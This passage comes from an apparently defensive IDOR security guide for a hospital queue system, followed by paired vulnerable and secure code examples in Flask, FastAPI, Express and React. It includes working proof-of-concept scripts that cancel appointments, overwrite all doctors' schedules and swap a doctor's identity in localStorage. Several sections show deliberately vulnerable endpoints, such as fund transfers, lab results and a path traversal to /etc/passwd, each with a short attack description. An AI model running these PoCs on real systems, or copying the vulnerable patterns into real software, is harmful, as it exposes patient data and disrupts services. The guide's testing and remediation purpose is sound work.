    echo "[+] Cancelled appointment #${appt_id}"
  fi
done

echo "[*] Attack complete — hospital appointment system disrupted."
```

### **PoC 3: Doctor Schedule Sabotage (IDOR-04)**

```
#!/bin/bash
# A doctor account sabotages all other doctors' schedules

TOKEN="<any_valid_doctor_jwt>"

echo "[*] Sabotaging all doctor schedules..."

for doctor_id in $(seq 1 10); do
  curl -s -X POST "http://localhost:8000/api/doctors/${doctor_id}/schedule" \
    -H "Authorization: Bearer ${TOKEN}" \
    -H "Content-Type: application/json" \
    -d '[{"day_of_week": 0, "start_time": "00:00", "end_time": "00:01"}]' \
    | python3 -c "import sys,json; d=json.load(sys.stdin); print(f'[+] Doctor {${doctor_id}} schedule cleared: {d}')" \
    2>/dev/null
done

echo "[*] All doctor schedules replaced with 1-minute Monday slots."
```

###

### **PoC 4: Client-Side Doctor Identity Swap (IDOR-05)**

```
// Run in browser DevTools console while logged in as Doctor A
// This loads Doctor B's appointment data in the DoctorDashboard

// Step 1: Find the current user object
const currentUser = JSON.parse(localStorage.getItem('user'));
console.log('Current doctor user_id:', currentUser.id);  // e.g., 5

// Step 2: Enumerate other doctor user_ids (you can check /api/doctors endpoint)
const { data: doctors } = await axios.get('/api/doctors');
const targetDoctor = doctors.find(d => d.user_id !== currentUser.id);
console.log('Target doctor user_id:', targetDoctor.user_id);  // e.g., 3

// Step 3: Swap the user_id in localStorage
currentUser.id = targetDoctor.user_id;
localStorage.setItem('user', JSON.stringify(currentUser));

// Step 4: Reload — DoctorDashboard now loads target doctor's data
location.reload();
// → Now viewing Doctor #3's appointments while authenticated as Doctor A
```

##

## **8\. Testing IDOR Vulnerabilities**

### **Manual Test Matrix**

For each endpoint that accepts a resource ID, perform these tests:

| Test \# | Scenario | Expected Result (Secure) | Fail Result (Vulnerable) |
| :---- | :---- | :---- | :---- |
| T1 | Anonymous request (no token) | 401 Unauthorized | 200 OK with data |
| T2 | Valid token, own resource | 200 OK with data | *(baseline)* |
| T3 | Valid token, other user's ID | 403 Forbidden | 200 OK with other user's data |
| T4 | Valid token, non-existent ID | 404 Not Found | 200 OK with empty/null |
| T5 | Doctor token, other doctor's ID | 403 Forbidden | 200 OK |
| T6 | Patient token, admin-only endpoint | 403 Forbidden | 200 OK |

###

### **Automated Test Examples (pytest)**

```
# tests/test_idor.py
import pytest
from fastapi.testclient import TestClient
from main import app

client = TestClient(app)

class TestIDOR:

    def test_queue_requires_authentication(self):
        """IDOR-01: Queue endpoint must reject unauthenticated requests."""
        response = client.get("/api/doctors/1/queue")
        assert response.status_code == 401, \
            f"Expected 401, got {response.status_code} — IDOR-01 confirmed!"

    def test_today_requires_authentication(self):
        """IDOR-02: Today's appointments must reject unauthenticated requests."""
        response = client.get("/api/doctors/1/appointments/today")
        assert response.status_code == 401, \
            f"Expected 401, got {response.status_code} — IDOR-02 confirmed!"

    def test_cancel_requires_ownership(self, patient_a_token, patient_b_appointment_id):
        """IDOR-03: Patient A cannot cancel Patient B's appointment."""
        response = client.post(
            f"/api/appointments/{patient_b_appointment_id}/cancel",
            headers={"Authorization": f"Bearer {patient_a_token}"}
        )
        assert response.status_code == 403, \
            f"Expected 403, got {response.status_code} — IDOR-03 confirmed!"

    def test_schedule_requires_ownership(self, doctor_a_token, doctor_b_id):
        """IDOR-04: Doctor A cannot modify Doctor B's schedule."""
        response = client.post(
            f"/api/doctors/{doctor_b_id}/schedule",
            headers={"Authorization": f"Bearer {doctor_a_token}"},
            json=[{"day_of_week": 0, "start_time": "09:00", "end_time": "17:00"}]
        )
        assert response.status_code == 403, \
            f"Expected 403, got {response.status_code} — IDOR-04 confirmed!"

    def test_patient_cannot_see_queue(self, patient_token):
        """Patients should not directly access provider queues."""
        response = client.get(
            "/api/doctors/1/queue",
            headers={"Authorization": f"Bearer {patient_token}"}
        )
        assert response.status_code == 403, \
            f"Expected 403, got {response.status_code}"
```

###

### **Quick Verification Script**

```
#!/bin/bash
# Quick IDOR check — run against local instance

BASE="http://localhost:8000"
RED='\033[0;31m'
GREEN='\033[0;32m'
NC='\033[0m'

check() {
  local desc="$1"
  local expected="$2"
  local actual=$(curl -s -o /dev/null -w "%{http_code}" "${@:3}")
  if [ "$actual" = "$expected" ]; then
    echo -e "${GREEN}[PASS]${NC} $desc (got $actual)"
  else
    echo -e "${RED}[FAIL]${NC} $desc — expected $expected, got $actual"
  fi
}

echo "=== IDOR Verification ==="

check "IDOR-01: queue no auth" "401" "${BASE}/api/doctors/1/queue"
check "IDOR-02: today no auth" "401" "${BASE}/api/doctors/1/appointments/today"
check "IDOR-04: schedule no auth" "401" -X POST "${BASE}/api/doctors/1/schedule" \
  -H "Content-Type: application/json" -d "[]"

echo "=== Done ==="
```

## **9\. IDOR Prevention Checklist**

Use this checklist during code review for every new endpoint added to the application.

### **Pre-Merge Code Review Checklist**

```
IDOR PREVENTION CODE REVIEW — Hospital Queue Management System
================================================================

Endpoint Being Reviewed: ______________________________
File: ______________________________
Reviewer: ______________________________

TIER 1 — AUTHENTICATION
[ ] Does the handler have `current_user: User = Depends(get_current_user)`
    or `Depends(require_role(...))` as a parameter?
[ ] Is there a documented reason if this endpoint is intentionally public?
[ ] Are there no code paths that bypass the Depends() injection?

TIER 2 — ROLE AUTHORIZATION
[ ] If this action is role-restricted, does `require_role(...)` enforce it?
[ ] Are the allowed roles the minimum necessary for this operation?
[ ] Is "admin" required for cross-user administrative actions?

TIER 3 — OWNERSHIP / OBJECT-LEVEL AUTHORIZATION
[ ] Does the endpoint accept any ID in the URL path or request body
    that references a resource (appointment_id, doctor_id, user_id, etc.)?
[ ] If YES: Is there an explicit ownership check comparing the resource's
    owner field against `current_user.id`?
[ ] Is the ownership check applied BEFORE any data mutation occurs?
[ ] Is there a role-based bypass for admin users that is explicitly justified?
[ ] Was the resource fetched from the database before the ownership
    check (not using client-provided value directly)?

FRONTEND (if applicable)
[ ] Are any IDs used for API calls derived from server responses
    (not localStorage or URL params)?
[ ] Does the frontend call backend 'me' endpoints for identity resolution
    rather than relying on locally stored user objects?
[ ] Are all security decisions (route access, feature visibility) validated
    server-side independently of client-side checks?

RESULT
[ ] APPROVED — All checks pass
[ ] REJECTED — Issues found:
    _________________________________________________
    _________________________________________________
```

###

### **Pattern Anti-Pattern Quick Reference**

| ❌ IDOR Anti-Pattern | ✅ Secure Alternative |
| :---- | :---- |
| def handler(id: int, db: DB): (no auth) | def handler(id: int, db: DB, user: User \= Depends(get\_current\_user)): |
| resource \= db.query(Model).filter(Model.id \== id).first() without ownership check | Add: if resource.owner\_id \!= current\_user.id: raise HTTPException(403, ...) |
| require\_role("doctor") without object-scope check | Add: if current\_user.role \== DOCTOR: check my\_doctor.id \== path\_doctor\_id |
| user.id from localStorage for API calls | Call GET /api/auth/me or similar backend endpoint |
| doctors.find(d \=\> d.user\_id \=== user.id) (frontend ID match) | Use GET /api/doctors/me/profile (backend resolution) |
| Returning all records: db.query(Model).all() | Filter to scope: db.query(Model).filter(Model.owner\_id \== current\_user.id).all() |

##

## **10\. Remediation Priority Matrix**

All IDOR findings are mapped to remediation actions sorted by impact and exploitability.

| ID | Endpoint | Severity | Effort | Action Required |
| :---- | :---- | :---- | :---- | :---- |
| IDOR-01 | GET /api/doctors/{id}/queue | 🔴 Critical | Low | Add Depends(get\_current\_user) \+ doctor ownership check |
| IDOR-02 | GET /api/doctors/{id}/appointments/today | 🔴 Critical | Low | Add Depends(get\_current\_user) \+ doctor ownership check |
| IDOR-03 | POST /api/appointments/{id}/cancel | 🔴 Critical | Low | Add ownership check matching check\_in endpoint pattern |
| IDOR-04a | POST /api/doctors/{id}/schedule | 🟠 High | Low | Add my\_doctor.id \== doctor\_id ownership check for doctor role |
| IDOR-04b | PUT /api/doctors/{id}/consultation-time | 🟠 High | Low | Same fix as IDOR-04a |
| IDOR-05 | DoctorDashboard.jsx client-side ID | 🟡 Medium | Medium | Add GET /api/doctors/me/profile backend endpoint \+ update frontend |

###

### **Code Change Summary (LOC estimate)**

| IDOR | Files Changed | Lines Added | Lines Removed |
| :---- | :---- | :---- | :---- |
| IDOR-01 | doctor\_routes.py | \~12 | 0 |
| IDOR-02 | doctor\_routes.py | \~10 | 0 |
| IDOR-03 | appointment\_routes.py | \~5 | 0 |
| IDOR-04 | doctor\_routes.py | \~14 | 0 |
| IDOR-05 | doctor\_routes.py (new endpoint) \+ DoctorDashboard.jsx | \~15 | \~5 |
| **Total** | **3 files** | **\~56** | **\~5** |

All IDOR fixes are additive — they only add authorization checks and do not change any data access logic. Risk of regression is low.

##

## **Appendix A: IDOR Vocabulary Reference**

| Term | Definition |
| :---- | :---- |
| **IDOR** | Insecure Direct Object Reference — accessing resources directly by ID without authorization check |
| **BOLA** | Broken Object Level Authorization — OWASP API Security Top 10 \#1 (same concept as IDOR for APIs) |
| **Ownership Check** | Verifying resource.owner\_id \== current\_user.id before returning/mutating a resource |
| **Role Gate** | Verifying current\_user.role is in the allowed set before executing an action |
| **Object Scope** | Limiting queries to only the objects a user is authorized to see (e.g., WHERE patient\_id \= :me) |
| **Enumeration** | Incrementally guessing sequential IDs (1, 2, 3...) to discover and access unauthorized resources |
| **Horizontal IDOR** | A user accesses another user's data at the same privilege level (e.g., patient → patient) |
| **Vertical IDOR** | A user accesses data at a higher privilege level (e.g., patient → admin data) |
| **PHI** | Protected Health Information — HIPAA-regulated patient data (names, diagnoses, appointment records) |

##

## **Appendix B: Related Security Findings Cross-Reference**

| This Guide | security-analysis-report.md | Description |
| :---- | :---- | :---- |
| IDOR-01 | Finding \#5 | IDOR in Doctor Queue Access |
| IDOR-02 | Finding \#5 | IDOR in Today's Appointments Access |
| IDOR-03 | Finding \#7 | Missing Authorization on Cancel Appointment |
| IDOR-04 | Finding \#14 | Missing Authorization on Doctor Schedule Modification |
| IDOR-05 | Finding A6 | Doctor Identity via Client-Side User ID |

---

*This guide was generated through direct code-level analysis of the following files:*
backend/auth.py · backend/models.py · backend/schemas.py · backend/routes/doctor\_routes.py · backend/routes/appointment\_routes.py · backend/routes/admin\_routes.py · backend/routes/auth\_routes.py · frontend/src/pages/DoctorDashboard.jsx

*All code examples are derived from the actual application source — not hypothetical samples.*

# E.2 & E.3

## **Example 1 — View User Profile by ID**

**Scenario:** A social platform lets users view profiles via /users/\<id\>. Any logged-in user can view any other user's private profile data by changing the ID.
**Language:** Python (Flask)
**IDOR Type:** Horizontal

### **Vulnerable**

```
@app.route('/api/users/<int:user_id>', methods=['GET'])
@login_required
def get_user_profile(user_id):
    # ❌ No check — any authenticated user can view any profile
    user = User.query.get_or_404(user_id)
    return jsonify({
        "id": user.id,
        "name": user.name,
        "email": user.email,          # Private data exposed
        "phone": user.phone,          # Private data exposed
        "address": user.address,      # Private data exposed
        "date_of_birth": str(user.dob)
    })
```

**Attack:** User A (id=10) requests GET /api/users/11 and sees User B's email, phone, address.

###

### **Secure**

```
@app.route('/api/users/<int:user_id>', methods=['GET'])
@login_required
def get_user_profile(user_id):
    user = User.query.get_or_404(user_id)

    # ✅ Ownership check: only the user themselves or an admin can see full profile
    if user.id != current_user.id and not current_user.is_admin:
        # Return limited public-only data
        return jsonify({"id": user.id, "name": user.name})

    return jsonify({
        "id": user.id,
        "name": user.name,
        "email": user.email,
        "phone": user.phone,
        "address": user.address,
        "date_of_birth": str(user.dob)
    })
```

**Fix Applied:** Ownership check compares user.id with current\_user.id. Non-owners get only public fields.

##

## **Example 2 — Download Invoice by ID**

**Scenario:** An e-commerce site serves invoices at /invoices/\<id\>/download. Any customer can download any other customer's invoice by guessing the ID.
**Language:** Node.js (Express)
**IDOR Type:** Horizontal

### **Vulnerable**

```
app.get('/api/invoices/:invoiceId/download', authenticate, async (req, res) => {
  const invoice = await Invoice.findById(req.params.invoiceId);
  if (!invoice) return res.status(404).json({ error: 'Invoice not found' });

  // ❌ No ownership check — any user can download any invoice
  const filePath = path.join(__dirname, 'invoices', invoice.filename);
  res.download(filePath);
});
```

**Attack:** Customer A requests GET /api/invoices/5001/download and gets Customer B's invoice with their name, address, and purchase details.

###

### **Secure**

```
app.get('/api/invoices/:invoiceId/download', authenticate, async (req, res) => {
  const invoice = await Invoice.findById(req.params.invoiceId);
  if (!invoice) return res.status(404).json({ error: 'Invoice not found' });

  // ✅ Verify the invoice belongs to the requesting user
  if (invoice.customerId.toString() !== req.user.id.toString()) {
    return res.status(403).json({ error: 'Access denied' });
  }

  const filePath = path.join(__dirname, 'invoices', invoice.filename);
  res.download(filePath);
});
```

**Fix Applied:** Compare invoice.customerId against req.user.id before serving the file.

##

## **Example 3 — Delete Blog Post by ID**

**Scenario:** A blogging platform lets authors delete posts via DELETE /posts/\<id\>. Any authenticated user can delete any post, not just their own.
**Language:** Python (FastAPI)
**IDOR Type:** Horizontal

### **Vulnerable**

```
@router.delete("/posts/{post_id}")
def delete_post(post_id: int, db: Session = Depends(get_db),
                current_user: User = Depends(get_current_user)):
    post = db.query(Post).filter(Post.id == post_id).first()
    if not post:
        raise HTTPException(404, "Post not found")
    # ❌ Any logged-in user can delete any post
    db.delete(post)
    db.commit()
    return {"message": "Post deleted"}
```

**Attack:** DELETE /posts/42 — User deletes a viral post written by someone else.

### **Secure**

```
@router.delete("/posts/{post_id}")
def delete_post(post_id: int, db: Session = Depends(get_db),
                current_user: User = Depends(get_current_user)):
    post = db.query(Post).filter(Post.id == post_id).first()
    if not post:
        raise HTTPException(404, "Post not found")
    # ✅ Only the author or a moderator can delete
    if post.author_id != current_user.id and current_user.role != "moderator":
        raise HTTPException(403, "You can only delete your own posts")
    db.delete(post)
    db.commit()
    return {"message": "Post deleted"}
```

**Fix Applied:** Check post.author\_id \== current\_user.id before deletion. Moderator role bypasses for content policy.

## **Example 4 — Transfer Funds Between Accounts**

**Scenario:** A banking API allows money transfers. The from\_account field in the request body is trusted, allowing a user to initiate transfers from someone else's account.
**Language:** Python (Flask)
**IDOR Type:** Horizontal (Financial)

### **Vulnerable**

```
@app.route('/api/transfer', methods=['POST'])
@login_required
def transfer_funds():
    data = request.get_json()
    from_account = Account.query.get(data['from_account_id'])
    to_account = Account.query.get(data['to_account_id'])
    amount = data['amount']

    if not from_account or not to_account:
        return jsonify({"error": "Account not found"}), 404

    # ❌ No check that from_account belongs to current_user
    if from_account.balance < amount:
        return jsonify({"error": "Insufficient funds"}), 400

    from_account.balance -= amount
    to_account.balance += amount
    db.session.commit()
    return jsonify({"message": f"Transferred ${amount}"})
```

**Attack:** Attacker sends {"from\_account\_id": 999, "to\_account\_id": 1, "amount": 50000} — draining someone else's account.

### **Secure**

```
@app.route('/api/transfer', methods=['POST'])
@login_required
def transfer_funds():
    data = request.get_json()
    to_account = Account.query.get(data['to_account_id'])
    amount = data['amount']

    # ✅ Always derive the source account from the authenticated user
    from_account = Account.query.filter_by(owner_id=current_user.id).first()
    if not from_account or not to_account:
        return jsonify({"error": "Account not found"}), 404

    if from_account.balance < amount:
        return jsonify({"error": "Insufficient funds"}), 400

    from_account.balance -= amount
    to_account.balance += amount
    db.session.commit()
    return jsonify({"message": f"Transferred ${amount}"})
```

**Fix Applied:** Ignore the user-supplied from\_account\_id entirely. Derive the source account from current\_user.id on the server.

## **Example 5 — View Order Details**

**Scenario:** An online store shows order details at /orders/\<id\>. Any logged-in customer can view any order including items, amounts, and delivery addresses.
**Language:** Node.js (Express)
**IDOR Type:** Horizontal

### **Vulnerable**

```
app.get('/api/orders/:orderId', authenticate, async (req, res) => {
  // ❌ Fetches any order by ID with no ownership validation
  const order = await Order.findById(req.params.orderId).populate('items');
  if (!order) return res.status(404).json({ error: 'Order not found' });
  res.json(order);
});
```

**Attack:** GET /api/orders/60f1a... — Attacker sees another customer's full order with delivery address.

### **Secure**

```
app.get('/api/orders/:orderId', authenticate, async (req, res) => {
  // ✅ Filter by both order ID and the authenticated user's ID
  const order = await Order.findOne({
    _id: req.params.orderId,
    customerId: req.user.id        // Only returns if the order belongs to this user
  }).populate('items');

  if (!order) return res.status(404).json({ error: 'Order not found' });
  res.json(order);
});
```

**Fix Applied:** Use findOne with both \_id and customerId — if the order doesn't belong to the user, it returns null (appearing as 404, not 403 — avoids leaking existence).

## **Example 6 — Edit Employee Salary Record**

**Scenario:** An HR portal allows managers to update salaries. A regular employee can PUT to /employees/\<id\>/salary and modify anyone's pay — including their own.
**Language:** Python (Django)
**IDOR Type:** Vertical (Privilege Escalation)

### **Vulnerable**

```
class SalaryUpdateView(APIView):
    permission_classes = [IsAuthenticated]

    def put(self, request, employee_id):
        employee = get_object_or_404(Employee, pk=employee_id)
        # ❌ Any authenticated user can update any employee's salary
        employee.salary = request.data.get('salary')
        employee.save()
        return Response({"message": "Salary updated"})
```

**Attack:** Regular employee sends PUT /employees/1/salary {"salary": 999999} and gives themselves a raise.

###

### **Secure**

```
class SalaryUpdateView(APIView):
    permission_classes = [IsAuthenticated]

    def put(self, request, employee_id):
        # ✅ Only HR managers or directors can modify salaries
        if not request.user.groups.filter(name__in=['HR_Manager', 'Director']).exists():
            return Response({"error": "Insufficient permissions"}, status=403)

        employee = get_object_or_404(Employee, pk=employee_id)

        # ✅ Prevent self-modification even for HR
        if employee.user_id == request.user.id:
            return Response({"error": "Cannot modify your own salary"}, status=403)

        employee.salary = request.data.get('salary')
        employee.save()
        return Response({"message": "Salary updated"})
```

**Fix Applied:** Role gate (HR only) \+ self-modification prevention. Two independent checks.

##

## **Example 7 — Access Private File via Path**

**Scenario:** A document management system serves files at /files?name=\<filename\>. Users can manipulate the filename parameter to access other users' files.
**Language:** Node.js (Express)
**IDOR Type:** Path Traversal \+ IDOR

### **Vulnerable**

```
app.get('/api/files', authenticate, (req, res) => {
  const filename = req.query.name;
  // ❌ User-controlled path — can use ../../../etc/passwd or other users' filenames
  const filePath = path.join(__dirname, 'uploads', filename);
  if (!fs.existsSync(filePath)) return res.status(404).send('Not found');
  res.sendFile(filePath);
});
```

**Attack:** GET /api/files?name=../../../etc/passwd or GET /api/files?name=user\_42/tax\_return.pdf

### **Secure**

```
app.get('/api/files', authenticate, (req, res) => {
  const filename = req.query.name;

  // ✅ Sanitize: strip directory traversal characters
  const sanitized = path.basename(filename);

  // ✅ Scope to user's own directory only
  const userDir = path.join(__dirname, 'uploads', String(req.user.id));
  const filePath = path.join(userDir, sanitized);

  // ✅ Verify resolved path is still within the user's directory
  if (!filePath.startsWith(userDir)) {
    return res.status(403).json({ error: 'Access denied' });
  }

  if (!fs.existsSync(filePath)) return res.status(404).send('Not found');
  res.sendFile(filePath);
});
```

**Fix Applied:** path.basename() strips traversal, files are scoped to user's subdirectory, and final path is validated.

## **Example 8 — Update Shipping Address**

**Scenario:** A delivery app lets users update their shipping address via PUT /addresses/\<id\>. Any user can modify another user's address to redirect packages.
**Language:** Python (FastAPI)
**IDOR Type:** Horizontal

### **Vulnerable**

```
@router.put("/addresses/{address_id}")
def update_address(address_id: int, payload: AddressUpdate,
                   db: Session = Depends(get_db),
                   current_user: User = Depends(get_current_user)):
    address = db.query(Address).filter(Address.id == address_id).first()
    if not address:
        raise HTTPException(404, "Address not found")
    # ❌ No ownership check — any user can change any address
    address.street = payload.street
    address.city = payload.city
    address.zip_code = payload.zip_code
    db.commit()
    return {"message": "Address updated"}
```

**Attack:** Attacker changes a target user's address right before a high-value delivery is shipped.

### **Secure**

```
@router.put("/addresses/{address_id}")
def update_address(address_id: int, payload: AddressUpdate,
                   db: Session = Depends(get_db),
                   current_user: User = Depends(get_current_user)):
    # ✅ Query scoped to current user — impossible to access another user's address
    address = db.query(Address).filter(
        Address.id == address_id,
        Address.user_id == current_user.id   # Ownership enforced at query level
    ).first()
    if not address:
        raise HTTPException(404, "Address not found")

    address.street = payload.street
    address.city = payload.city
    address.zip_code = payload.zip_code
    db.commit()
    return {"message": "Address updated"}
```

**Fix Applied:** Add Address.user\_id \== current\_user.id to the query filter. If the address belongs to a different user, the query returns null — indistinguishable from "not found."

## **Example 9 — Fetch Chat Messages by Conversation ID**

**Scenario:** A messaging app loads conversations on the frontend using a conversation ID from the URL. Any user can change the URL to read other people's private messages.
**Language:** JavaScript (React)
**IDOR Type:** Client-Side IDOR

### **Vulnerable**

```
function ChatWindow() {
  const { conversationId } = useParams();    // ← URL-controlled
  const [messages, setMessages] = useState([]);

  useEffect(() => {
    // ❌ Directly uses URL param — user changes /chat/999 to read others' chats
    fetch(`/api/conversations/${conversationId}/messages`, {
      headers: { Authorization: `Bearer ${localStorage.getItem('token')}` }
    })
      .then(r => r.json())
      .then(setMessages);
  }, [conversationId]);

  return <div>{messages.map(m => <p key={m.id}>{m.text}</p>)}</div>;
}
```

**Attack:** User navigates to /chat/1042 in the URL bar and reads a private conversation they're not part of. Backend doesn't check membership.

###

### **Secure — Backend Fix**

```
# Backend: Enforce conversation membership
@app.route('/api/conversations/<int:conv_id>/messages')
@login_required
def get_messages(conv_id):
    # ✅ Verify the user is a participant in this conversation
    membership = ConversationMember.query.filter_by(
        conversation_id=conv_id,
        user_id=current_user.id
    ).first()
    if not membership:
        return jsonify({"error": "Access denied"}), 403

    messages = Message.query.filter_by(conversation_id=conv_id).all()
    return jsonify([m.to_dict() for m in messages])
```

### **Secure — Frontend Fix**

```
function ChatWindow() {
  const { conversationId } = useParams();
  const [messages, setMessages] = useState([]);
  const [error, setError] = useState(null);

  useEffect(() => {
    fetch(`/api/conversations/${conversationId}/messages`, {
      headers: { Authorization: `Bearer ${localStorage.getItem('token')}` }
    })
      .then(r => {
        if (r.status === 403) throw new Error('Access denied');    // ✅ Handle 403
        return r.json();
      })
      .then(setMessages)
      .catch(err => setError(err.message));
  }, [conversationId]);

  if (error) return <p className="error">{error}</p>;              // ✅ Show error
  return <div>{messages.map(m => <p key={m.id}>{m.text}</p>)}</div>;
}
```

**Fix Applied:** Backend checks conversation membership table. Frontend handles 403 gracefully.

## **Example 10 — Admin Impersonate User**

**Scenario:** An admin panel has an "impersonate user" feature at /admin/impersonate/\<id\>. The endpoint only checks if the caller is authenticated but not if they are actually an admin.
**Language:** Python (Flask)
**IDOR Type:** Vertical (Privilege Escalation)

### **Vulnerable**

```
@app.route('/admin/impersonate/<int:user_id>', methods=['POST'])
@login_required
def impersonate(user_id):
    # ❌ Only checks login — any user can impersonate anyone including admins
    target = User.query.get_or_404(user_id)
    session['impersonating'] = target.id
    session['original_user'] = current_user.id
    return jsonify({"message": f"Now impersonating {target.name}"})
```

**Attack:** Regular user sends POST /admin/impersonate/1 and takes over the super-admin account.

### **Secure**

```
@app.route('/admin/impersonate/<int:user_id>', methods=['POST'])
@login_required
def impersonate(user_id):
    # ✅ Strict role check
    if current_user.role != 'super_admin':
        abort(403)

    target = User.query.get_or_404(user_id)

    # ✅ Cannot impersonate other super_admins
    if target.role == 'super_admin':
        return jsonify({"error": "Cannot impersonate super admins"}), 403

    # ✅ Audit log for accountability
    AuditLog.create(
        actor_id=current_user.id,
        action='impersonate',
        target_id=target.id,
        ip_address=request.remote_addr
    )

    session['impersonating'] = target.id
    session['original_user'] = current_user.id
    return jsonify({"message": f"Now impersonating {target.name}"})
```

**Fix Applied:** Role gate (super\_admin only), prevent impersonating other super\_admins, and full audit trail.

## **Example 11 — Cancel Subscription by ID**

**Scenario:** A SaaS product lets users cancel subscriptions via POST /subscriptions/\<id\>/cancel. Any user can cancel another user's subscription.
**Language:** Node.js (Express)
**IDOR Type:** Horizontal

### **Vulnerable**

```
app.post('/api/subscriptions/:subId/cancel', authenticate, async (req, res) => {
  const subscription = await Subscription.findById(req.params.subId);
  if (!subscription) return res.status(404).json({ error: 'Not found' });

  // ❌ No ownership check — any user cancels any subscription
  subscription.status = 'cancelled';
  subscription.cancelledAt = new Date();
  await subscription.save();
  res.json({ message: 'Subscription cancelled' });
});
```

**Attack:** Competitor cancels a business's premium subscription, causing service disruption.

###

### **Secure**

```
app.post('/api/subscriptions/:subId/cancel', authenticate, async (req, res) => {
  // ✅ Query includes user scope — only finds subscriptions belonging to the user
  const subscription = await Subscription.findOne({
    _id: req.params.subId,
    userId: req.user.id
  });
  if (!subscription) return res.status(404).json({ error: 'Not found' });

  subscription.status = 'cancelled';
  subscription.cancelledAt = new Date();
  await subscription.save();

  // ✅ Send confirmation email to account owner
  await sendCancellationEmail(req.user.email, subscription.plan);
  res.json({ message: 'Subscription cancelled' });
});
```

**Fix Applied:** Scope the query with userId: req.user.id. Unknown subscriptions return 404, not 403, to avoid leaking existence.

##

## **Example 12 — View Medical Test Results**

**Scenario:** A health portal serves lab results at /results/\<id\>. Any patient can view another patient's blood work, diagnoses, and test results.
**Language:** Python (FastAPI)
**IDOR Type:** Horizontal (PHI/HIPAA)

### **Vulnerable**

```
@router.get("/results/{result_id}", response_model=LabResultOut)
def get_lab_result(result_id: int, db: Session = Depends(get_db),
                   current_user: User = Depends(get_current_user)):
    result = db.query(LabResult).filter(LabResult.id == result_id).first()
    if not result:
        raise HTTPException(404, "Result not found")
    # ❌ Any patient sees any other patient's lab results — HIPAA violation
    return result
```

**Attack:** Patient iterates GET /results/1, /results/2, etc. and collects other patients' HIV test results, blood panels, and diagnoses.

###

### **Secure**

```
@router.get("/results/{result_id}", response_model=LabResultOut)
def get_lab_result(result_id: int, db: Session = Depends(get_db),
                   current_user: User = Depends(get_current_user)):
    result = db.query(LabResult).filter(LabResult.id == result_id).first()
    if not result:
        raise HTTPException(404, "Result not found")

    # ✅ Patients can only see their own results
    if current_user.role == "patient" and result.patient_id != current_user.id:
        raise HTTPException(403, "Access denied")

    # ✅ Doctors can only see results for patients assigned to them
    if current_user.role == "doctor":
        is_assigned = db.query(DoctorPatient).filter(
            DoctorPatient.doctor_id == current_user.doctor_profile.id,
            DoctorPatient.patient_id == result.patient_id
        ).first()
        if not is_assigned:
            raise HTTPException(403, "This patient is not assigned to you")

    return result
```

**Fix Applied:** Role-specific ownership checks. Patients see their own; doctors see only their assigned patients.

##

## **Example 13 — Modify Product Review**

**Scenario:** An e-commerce site lets users edit reviews via PUT /reviews/\<id\>. Any user can edit any review — changing star ratings and text on products they never purchased.
**Language:** Node.js (Express)
**IDOR Type:** Horizontal

### **Vulnerable**

```
app.put('/api/reviews/:reviewId', authenticate, async (req, res) => {
  const review = await Review.findById(req.params.reviewId);
  if (!review) return res.status(404).json({ error: 'Not found' });

  // ❌ No check that the reviewer is the current user
  review.rating = req.body.rating;
  review.text = req.body.text;
  review.editedAt = new Date();
  await review.save();
  res.json(review);
});
```

**Attack:** Competitor changes 5-star reviews to 1-star on a rival's product page.

###

### **Secure**

```
app.put('/api/reviews/:reviewId', authenticate, async (req, res) => {
  const review = await Review.findById(req.params.reviewId);
  if (!review) return res.status(404).json({ error: 'Not found' });

  // ✅ Only the original reviewer can edit their review
  if (review.authorId.toString() !== req.user.id.toString()) {
    return res.status(403).json({ error: 'You can only edit your own reviews' });
  }

  // ✅ Validate rating range to prevent abuse
  const rating = parseInt(req.body.rating, 10);
  if (rating < 1 || rating > 5) {
    return res.status(400).json({ error: 'Rating must be between 1 and 5' });
  }

  review.rating = rating;
  review.text = req.body.text;
  review.editedAt = new Date();
  await review.save();
  res.json(review);
});
```

**Fix Applied:** review.authorId compared against req.user.id. Input validation added as defense-in-depth.

##

## **Example 14 — Access API Key by ID**

**Scenario:** A developer portal shows API keys at /api-keys/\<id\>. Any developer can view another developer's secret API keys by changing the ID.
**Language:** Python (Flask)
**IDOR Type:** Horizontal (Credential Theft)

### **Vulnerable**

```
@app.route('/api/api-keys/<int:key_id>', methods=['GET'])
@login_required
def get_api_key(key_id):
    api_key = ApiKey.query.get_or_404(key_id)
    # ❌ Returns the full secret key to any authenticated user
    return jsonify({
        "id": api_key.id,
        "name": api_key.name,
        "secret": api_key.secret,      # Full secret exposed
        "created_at": str(api_key.created_at)
    })
```

**Attack:** GET /api/api-keys/15 — Attacker obtains another developer's secret key and makes API calls on their behalf, incurring charges.

### **Secure**

```
@app.route('/api/api-keys/<int:key_id>', methods=['GET'])
@login_required
def get_api_key(key_id):
    # ✅ Query scoped to current user
    api_key = ApiKey.query.filter_by(id=key_id, owner_id=current_user.id).first()
    if not api_key:
        abort(404)

    return jsonify({
        "id": api_key.id,
        "name": api_key.name,
        "secret_prefix": api_key.secret[:8] + "...",  # ✅ Only show prefix
        "created_at": str(api_key.created_at)
    })
```

**Fix Applied:** Query scoped to owner\_id, and secret is masked — full secret is only shown once at creation time.

## **Example 15 — Bulk Export User Records**

**Scenario:** An admin panel allows exporting user data as CSV. The frontend sends the list of user IDs to export. An attacker modifies the request to include all user IDs in the system.
**Language:** JavaScript (React \+ Express)
**IDOR Type:** Mass IDOR / Bulk Export

### **Vulnerable — Frontend**

```
const handleExport = async () => {
  // ❌ Sends user-selected IDs — attacker can modify in DevTools to include all IDs
  const response = await fetch('/api/admin/export', {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${token}`
    },
    body: JSON.stringify({ userIds: selectedUserIds })   // ← attacker modifies this
  });
  const blob = await response.blob();
  downloadFile(blob, 'users.csv');
};
```

### **Vulnerable — Backend**

```
app.post('/api/admin/export', authenticate, async (req, res) => {
  // ❌ Trusts client-supplied IDs — no limit, no audit trail
  const users = await User.find({ _id: { $in: req.body.userIds } });
  const csv = convertToCSV(users);
  res.setHeader('Content-Type', 'text/csv');
  res.send(csv);
});
```

**Attack:** Attacker intercepts the request and replaces userIds with every ID in the database, exporting the entire user table.

### **Secure — Backend**

```
app.post('/api/admin/export', authenticate, async (req, res) => {
  // ✅ Strict role check
  if (req.user.role !== 'admin') return res.status(403).json({ error: 'Admin only' });

  const userIds = req.body.userIds;

  // ✅ Cap the number of records per export
  if (!Array.isArray(userIds) || userIds.length > 100) {
    return res.status(400).json({ error: 'Maximum 100 records per export' });
  }

  // ✅ Validate all IDs are proper ObjectIds
